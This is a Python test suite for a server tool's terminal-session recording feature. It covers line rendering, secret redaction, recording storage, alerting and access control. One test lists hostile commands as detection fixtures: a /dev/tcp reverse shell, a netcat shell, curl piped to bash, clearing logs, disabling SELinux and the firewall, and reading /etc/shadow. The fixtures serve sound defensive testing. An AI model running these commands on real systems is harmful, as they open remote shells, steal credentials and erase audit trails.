import base64
import hashlib
import json
import os
import pwd
import sqlite3
import stat
import sys
import tempfile
import time
import unittest
from contextlib import closing
from pathlib import Path
from unittest import mock

from fastapi import HTTPException
from fastapi.testclient import TestClient

sys.path.append(os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "py")))

from test_permissions_matrix import load_server_module
from test_webhooks import Receiver

from fortress import terminal_recording
from fortress.terminal import TerminalSessionManager
from fortress.terminal_recording import RecordingStopped, RecordingStore, redact, render_line, suspicious_rules


class TextTests(unittest.TestCase):
    def test_edited_lines_are_read_as_they_look(self):
        for raw, expected in (
            ("$ lz\b\x1b[Ks\r\n", "$ ls"),
            ("$ ls\b\b\x1b[1@xls\r\n", "$ xls"),
            ("$ old command\r\x1b[K$ new\r\n", "$ new"),
            ("\x1b]0;title\x07\x1b[01;32muser\x1b[0m$ id\r\n", "user$ id"),
            ("$ echo 1234567 \r89\r\n", "$ echo 123456789"),
            ("$ abc\b\b\x1b[1P\r\n", "$ ac"),
        ):
            with self.subTest(raw=raw):
                self.assertEqual(render_line(raw), expected)

    def test_secrets_are_redacted_and_ordinary_output_is_not(self):
        secret = "hunter2-value"
        for line in (
            f"export DB_PASSWORD={secret}", f'{{"api_key": "{secret}", "x": 1}}', f"  client_secret: {secret}",
            f"Authorization: Bearer {secret}", f"curl -H 'X-API-Key: {secret}' https://host", f"tool --token {secret} run",
            f"mysql -u root -p{secret} app", f"curl -u admin:{secret} https://host", f"git clone https://bob:{secret}@host/x",
            f"CREATE USER a IDENTIFIED BY '{secret}';", f"sshpass -p {secret} ssh host", f"PGPASSWORD='{secret} x' psql",
        ):
            with self.subTest(line=line):
                self.assertNotIn(secret, redact(line))
                self.assertIn("[redacted]", redact(line))
        self.assertNotIn("abcdefghij", redact("ghp_abcdefghijklmnopqrstuvwxyz0123456789"))
        self.assertNotIn("saltsalt", redact("root:$6$saltsalt$hashhashhashhash:19000:0"))
        for line in ("$ ls -la /etc", "password for bob", "Password: ", "0 tokens used", "https://host:8443/path", "ps -p 123"):
            with self.subTest(line=line):
                self.assertEqual(redact(line), line)

    def test_rules(self):
        for command, rule in (
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "reverse_shell"), ("nc -lvp 4444 -e /bin/sh", "reverse_shell"),
            ("curl -fsSL https://x.test/a.sh | sudo bash", "download_and_run"), ("bash <(curl -s https://x.test)", "download_and_run"),
            ("history -c", "log_tampering"), ("rm -rf /var/log/audit", "log_tampering"),
            ("systemctl stop systemd-journal-upload", "log_tampering"), ("export HISTFILE=/dev/null", "log_tampering"),
            ("setenforce 0", "protection_disabled"), ("iptables -F", "protection_disabled"),
            ("usermod -aG wheel bob", "account_change"), ("echo key >> ~/.ssh/authorized_keys", "account_change"),
            ("cat /etc/shadow", "credential_access"), ("cat /etc/fortress/fortress.env", "credential_access"),
        ):
            with self.subTest(command=command):
                self.assertEqual(suspicious_rules(f"[root@host ~]# {command}"), [rule])
        for command in (
            "ls /var/log", "curl -O https://x.test/a.tar", "systemctl status auditd", "history", "nc -z host 22",
            "tail -f /var/log/messages", "iptables -L", "cat ~/.ssh/id_ed25519.pub", "echo done > /tmp/x",
        ):
            with self.subTest(command=command):
                self.assertEqual(suspicious_rules(f"[root@host ~]# {command}"), [])

    def test_hostile_lines_take_little_time(self):
        for part in ("a", "password", "mysql ", "systemctl stop ", "://a:", "\x1b[999@", "-", "sh $( ", "curl "):
            line = (part * 16384)[:16384]
            started = time.perf_counter()
            redact(render_line(line))
            suspicious_rules(line)
            with self.subTest(part=part):
                self.assertLess(time.perf_counter() - started, 3)


class RecordingCase(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name) / "recordings"
        self.now = 1_800_000_000.0
        self.alerts, self.closed = [], []
        self.store = RecordingStore(str(self.root), retention_days=30, clock=lambda: self.now)

    def start(self):
        recording = self.store.start(
            {"actor": "bob", "target": "host", "container_name": None, "os_user": "bob", "shell": "/bin/bash"}, 80, 24,
            on_alert=lambda details, rule: self.alerts.append(rule), on_close=self.closed.append,
        )
        self.addCleanup(recording._file.close)
        return recording

    def events(self, recording):
        return [json.loads(line) for line in recording.path.read_text().splitlines()]

    def text(self, recording):
        return "".join(event[2] for event in self.events(recording)[1:] if event[1] == "o")


class RecordingTests(RecordingCase):
    def test_output_keeps_its_timing_and_the_file_matches_its_hash(self):
        recording = self.start()
        for piece in (b"$ l", b"s\r\n", "é".encode()[:1]):
            recording.output(piece)
            self.now += 0.25
        recording.output("é".encode()[1:] + b"\r\n")
        recording.resize(100, 30)
        recording.close("closed")
        header, *events = self.events(recording)
        self.assertEqual((header["version"], header["width"], header["height"]), (2, 80, 24))
        self.assertEqual(events, [[0, "o", "$ l"], [0.25, "o", "s\r\n"], [0.75, "o", "é\r\n"], [0.75, "r", "100x30"]])
        details = self.store.get(recording.details["id"])
        self.assertEqual((details["status"], details["end_reason"], details["duration_seconds"]), ("complete", "closed", 0.8))
        self.assertEqual(details["sha256"], hashlib.sha256(recording.path.read_bytes()).hexdigest())
        self.assertEqual(self.closed[0]["sha256"], details["sha256"])
        self.assertEqual(stat.S_IMODE(self.root.stat().st_mode), 0o700)
        self.assertEqual({stat.S_IMODE(path.stat().st_mode) for path in self.root.iterdir()}, {0o600})

    def test_a_secret_typed_one_key_at_a_time_is_redacted(self):
        recording = self.start()
        for key in "$ export API_TOKEN=abc123xyz":
            recording.output(key.encode())
        self.assertNotIn("API_TOKEN", recording.path.read_text())
        recording.output(b"\r\n$ echo \x1b[31mpass\x1b[0mword=letmein9\r\nplain\r\n")
        recording.close("closed")
        text = self.text(recording)
        self.assertEqual(text, "$ export API_TOKEN=[redacted]\r\n$ echo password=[redacted]\r\nplain\r\n")
        self.assertEqual(recording.details["redactions"], 2)

    def test_private_keys_are_removed_but_a_fake_header_hides_nothing(self):
        recording = self.start()
        body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\r\n" * 3
        recording.output(f"-----BEGIN PRIVATE KEY-----\r\n{body}-----END PRIVATE KEY-----\r\nafter\r\n".encode())
        recording.output(b"-----BEGIN PRIVATE KEY-----\r\n$ rm -rf /srv\r\nvisible\r\n")
        recording.close("closed")
        text = self.text(recording)
        self.assertNotIn("MIIE", text)
        for expected in ("[redacted private key]", "after", "$ rm -rf /srv", "visible"):
            self.assertIn(expected, text)

    def test_only_entered_commands_raise_alerts_and_each_rule_once(self):
        recording = self.start()
        recording.output(b"example: history -c\r\n")
        self.assertEqual(self.alerts, [])
        for _ in range(2):
            recording.output(b"$ history -c")
            recording.entered(b"\r")
            recording.output(b"\r\n")
        recording.output(b"setenforce 0\r\n")
        self.now += 60
        recording.entered(b"\r")
        self.now += 60
        recording.output(b"late output: setenforce 0\r\n")
        self.assertEqual(self.alerts, ["log_tampering"])

    def test_output_without_line_breaks_is_written_in_parts(self):
        recording = self.start()
        recording.output(b"x" * (terminal_recording.MAX_LINE_CHARS + 10))
        self.assertGreater(len(self.events(recording)), 1)
        recording.close("closed")
        self.assertEqual(len(self.text(recording)), terminal_recording.MAX_LINE_CHARS + 10)

    def test_limits_and_write_errors_stop_the_recording(self):
        self.store.max_bytes = 500
        recording = self.start()
        with self.assertRaises(RecordingStopped) as stopped:
            recording.output(b"line\r\n" * 200)
        self.assertEqual(stopped.exception.reason, "recording_limit")
        recording = self.start()
        with mock.patch.object(recording, "_file", mock.Mock(write=mock.Mock(side_effect=OSError(28, "No space left")))), \
                self.assertLogs(level="ERROR"), self.assertRaises(RecordingStopped) as stopped:
            recording.output(b"line\r\n")
        self.assertEqual(stopped.exception.reason, "recording_failed")
        with mock.patch.object(terminal_recording, "MIN_FREE_BYTES", 1 << 62), self.assertRaises(OSError):
            self.start()

    def test_listing_marks_interrupted_sessions_and_retention_deletes_old_ones(self):
        old = self.start()
        old.close("closed")
        self.now += 20 * 86400
        lost, live = self.start(), self.start()
        active = frozenset([live.details["id"]])
        (self.root / "junk.json").write_text("{}")
        status = {item["id"]: item["status"] for item in self.store.list(active)}
        self.assertEqual(status, {old.details["id"]: "complete", lost.details["id"]: "interrupted", live.details["id"]: "recording"})
        self.now += 15 * 86400
        self.assertEqual([item["id"] for item in self.store.prune(active)], [old.details["id"]])
        self.now += 30 * 86400
        self.assertEqual([item["id"] for item in self.store.prune(active)], [lost.details["id"]])
        self.assertTrue(live.path.exists())
        for bad in ("../x", "junk", "", live.details["id"] + "\n"):
            self.assertIsNone(self.store.get(bad))


class RecordedSessionTests(RecordingCase):
    """Runs a real shell on a PTY as the current user."""

    def setUp(self):
        super().setUp()
        self.store._clock = time.time
        self.manager = TerminalSessionManager()
        self.addCleanup(self.manager.shutdown)
        self.user = pwd.getpwuid(os.geteuid()).pw_name

    def open(self, recorded=True):
        recording = self.start() if recorded else None
        session = self.manager.create_host_session(
            owner_id="me", actor="bob", os_user=self.user, shell="/bin/sh", cols=80, rows=24, cwd="/", recording=recording,
        )
        return session, recording

    def write(self, session, text):
        self.manager.write(session["session_id"], "me", text.encode())

    def wait(self, condition):
        deadline = time.time() + 20
        while not condition():
            self.assertLess(time.time(), deadline, "timed out")
            time.sleep(0.05)

    def test_a_client_that_never_reads_is_still_recorded(self):
        session, recording = self.open()
        self.assertEqual(session["recording_id"], recording.details["id"])
        self.write(session, "echo mark$((40+2)); history -c\r")
        self.wait(lambda: self.alerts == ["log_tampering"] and "mark42" in recording.path.read_text())
        # Recording does not take the output away from the client.
        output = b""
        deadline = time.time() + 20
        while b"mark42" not in output and time.time() < deadline:
            output += self.manager.read(session["session_id"], "me")["output"]
        self.assertIn(b"mark42", output)
        self.manager.close(session["session_id"], "me")
        self.assertEqual(self.closed[0]["end_reason"], "closed_by_client")
        self.assertEqual(self.manager.active_recordings(), frozenset())

    def test_a_password_typed_at_a_hidden_prompt_is_not_recorded(self):
        session, recording = self.open()
        self.write(session, "stty -echo; printf 'ready>'; read answer; stty echo; echo len=${#answer}\r")
        self.wait(lambda: b"ready>" in bytes(self.manager._sessions[session["session_id"]].pending).split(b"len=")[-1])
        self.write(session, "typed-secret\r")
        self.wait(lambda: "len=12" in recording.path.read_text())
        self.manager.close(session["session_id"], "me")
        self.assertNotIn("typed-secret", recording.path.read_text())

    def test_the_session_ends_when_it_can_no_longer_be_recorded(self):
        self.store.max_bytes = 2000
        session, _ = self.open()
        self.write(session, "while :; do echo filling up the recording; done\r")
        self.wait(lambda: self.closed)
        self.assertEqual(self.closed[0]["end_reason"], "recording_limit")
        with self.assertRaises(HTTPException) as gone:
            self.manager.read(session["session_id"], "me")
        self.assertEqual(gone.exception.status_code, 404)

    def test_an_idle_recorded_session_expires_without_further_requests(self):
        self.manager.idle_timeout_seconds = 1
        self.open()
        self.wait(lambda: self.closed)
        self.assertEqual(self.closed[0]["end_reason"], "expired")

    def test_unrecorded_sessions_stay_unrecorded(self):
        session, _ = self.open(recorded=False)
        self.assertIsNone(session["recording_id"])
        self.write(session, "history -c\r")
        self.manager.close(session["session_id"], "me")
        self.assertEqual((self.alerts, self.closed, self.root.exists()), ([], [], False))


class RecordingRouteTests(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        root = Path(directory.name)
        self.receiver = Receiver(self)
        with mock.patch.dict(os.environ, {
            "FORTRESS_LOG_PATH": str(root / "fortress.log"), "FORTRESS_COMMAND_LOG_DB": str(root / "command_log.db"),
            "FORTRESS_ALERT_WEBHOOK_URL": self.receiver.url, "FORTRESS_ALERT_WEBHOOK_SECRET": "fixture-secret",
        }):
            self.server, name = load_server_module(str(root))
        self.addCleanup(sys.modules.pop, name, None)
        self.addCleanup(self.server.terminal_manager.shutdown)
        self.server.API_USERS_DB = str(root / "api_users.json")
        self.server.alert_store.path = str(root / "alerts.json")
        self.server.terminal_recordings.directory = str(root / "recordings")
        self.user = pwd.getpwuid(os.geteuid()).pw_name
        policy = {"os_user": self.user, "allow_root": True, "default_shell": "/bin/sh"}
        users = {
            "recorded": {"permissions": ["terminal_host"], "terminal_host": {**policy, "record_sessions": True}},
            "plain": {"permissions": ["terminal_host"], "terminal_host": policy},
            "auditor": {"permissions": ["terminal_recording_read"]},
            "alpha-auditor": {"permissions": ["terminal_recording_read"], "allowed_containers": ["alpha"]},
        }
        Path(self.server.API_USERS_DB).write_text(json.dumps({
            name: {"username": name, "allowed_containers": None, **record} for name, record in users.items()
        }))
        self.client = TestClient(self.server.app)

    def call(self, method, path, token, **options):
        return self.client.request(method, path, headers={"X-User-Token": token}, **options)

    def audits(self, action):
        with closing(sqlite3.connect(self.server.COMMAND_LOG_DB)) as db:
            rows = db.execute("SELECT actor, target, status, request_id, details FROM command_log WHERE action = ?", (action,)).fetchall()
        return [(*row[:4], json.loads(row[4])) for row in rows]

    def add_recording(self, container):
        recording = self.server.terminal_recordings.start(
            {"actor": "bob", "target": "container", "container_name": container, "os_user": "bob", "shell": "/bin/sh"}, 80, 24,
            on_alert=mock.Mock(), on_close=mock.Mock(),
        )
        recording.output(b"hello\r\n")
        recording.close("closed_by_client")
        return recording.details["id"]

    def wait(self, condition):
        deadline = time.time() + 20
        while not condition():
            self.assertLess(time.time(), deadline, "timed out")
            time.sleep(0.05)

    def test_a_session_is_recorded_listed_replayed_and_reported(self):
        response = self.call("POST", "/terminal/sessions", "recorded", json={"target": "host", "cwd": "/"})
        self.assertEqual(response.status_code, 200, response.text)
        request_id, session = response.headers["X-Fortress-Request-ID"], response.json()["session"]
        recording_id, path = session["recording_id"], f"/terminal/sessions/{session['session_id']}"
        listing = self.call("GET", "/terminal/recordings", "auditor").json()
        self.assertEqual([(item["id"], item["status"]) for item in listing["recordings"]], [(recording_id, "recording")])
        data = base64.b64encode(b"export MY_TOKEN=abc123xyz; history -c\r").decode()
        self.assertEqual(self.call("POST", f"{path}/input", "recorded", json={"data_b64": data}).status_code, 200)
        self.wait(lambda: self.receiver.requests)
        self.assertEqual(self.call("DELETE", path, "recorded").status_code, 200)

        event = json.loads(self.receiver.requests[0][2])
        self.assertEqual(
            (event["event"], event["type"], event["recording_id"], event["actor"], event["request_id"]),
            ("terminal.suspicious_command", "log_tampering", recording_id, "recorded", request_id),
        )
        cast = self.call("GET", f"/terminal/recordings/{recording_id}/cast", "auditor")
        self.assertEqual((cast.status_code, cast.headers["content-type"]), (200, "application/x-asciicast"))
        self.assertIn("MY_TOKEN=[redacted]", cast.text)
        closed, = self.audits("terminal_recording")
        self.assertEqual(closed[:4], ("recorded", "host", "success", request_id))
        self.assertEqual(closed[4]["sha256"], hashlib.sha256(cast.content).hexdigest())
        self.assertEqual(self.audits("terminal_session_create")[0][4]["recording_id"], recording_id)
        self.assertEqual(self.audits("terminal_alert")[0][2], "warning")
        self.assertEqual(self.audits("terminal_recording_read")[0][0], "auditor")
        everything = "".join(json.dumps(self.audits(action)) for action in ("terminal_alert", "terminal_recording"))
        self.assertNotIn("abc123xyz", everything + cast.text + json.dumps(event))

    def test_recording_is_opt_in_and_can_be_required_for_every_session(self):
        session = self.call("POST", "/terminal/sessions", "plain", json={"cwd": "/"}).json()["session"]
        self.assertIsNone(session["recording_id"])
        self.server.TERMINAL_RECORDING_ALL = True
        session = self.call("POST", "/terminal/sessions", "plain", json={"cwd": "/"}).json()["session"]
        self.assertRegex(session["recording_id"], "^[0-9a-f]{32}$")

    def test_a_session_that_cannot_be_recorded_does_not_start(self):
        with mock.patch.object(self.server.terminal_recordings, "start", side_effect=OSError("disk full")), self.assertLogs(level="ERROR"):
            response = self.call("POST", "/terminal/sessions", "recorded", json={})
        self.assertEqual(response.status_code, 503)
        self.assertEqual(self.audits("terminal_session_create")[0][2], "error")
        self.assertEqual(self.server.terminal_manager._sessions, {})
        # A session that fails to start leaves no recording behind.
        response = self.call("POST", "/terminal/sessions", "recorded", json={"cwd": "/missing-directory"})
        self.assertGreaterEqual(response.status_code, 400)
        self.assertEqual(list(Path(self.server.terminal_recordings.directory).glob("*.*")), [])

    def test_reading_needs_the_permission_and_container_scope(self):
        alpha, beta = self.add_recording("alpha"), self.add_recording("beta")
        host = self.server.terminal_recordings.start(
            {"actor": "bob", "target": "host", "container_name": None, "os_user": "bob", "shell": "/bin/sh"}, 80, 24,
            on_alert=mock.Mock(), on_close=mock.Mock(),
        )
        host.close("closed_by_client")
        for token, path, status in (
            ("recorded", "/terminal/recordings", 403), ("recorded", f"/terminal/recordings/{alpha}/cast", 403),
            ("alpha-auditor", "/terminal/recordings?container_name=beta", 403),
            ("alpha-auditor", f"/terminal/recordings/{beta}/cast", 403),
            ("alpha-auditor", f"/terminal/recordings/{host.details['id']}/cast", 403),
            ("alpha-auditor", f"/terminal/recordings/{alpha}/cast", 200), ("auditor", f"/terminal/recordings/{beta}/cast", 200),
            ("auditor", f"/terminal/recordings/{'0' * 32}/cast", 404), ("auditor", "/terminal/recordings/..%2Fapi_users/cast", 404),
        ):
            with self.subTest(token=token, path=path):
                self.assertEqual(self.call("GET", path, token).status_code, status)
        ids = lambda token, query="": {item["id"] for item in self.call("GET", f"/terminal/recordings{query}", token).json()["recordings"]}
        self.assertEqual(ids("alpha-auditor"), {alpha})
        self.assertEqual(ids("auditor"), {alpha, beta, host.details["id"]})
        self.assertEqual(ids("auditor", "?container_name=beta"), {beta})
        self.assertEqual(self.call("GET", "/terminal/recordings?limit=1", "auditor").json()["total"], 3)
        self.assertEqual([row[2] for row in self.audits("terminal_recording_read")].count("error"), 3)


if __name__ == "__main__":
    unittest.main()
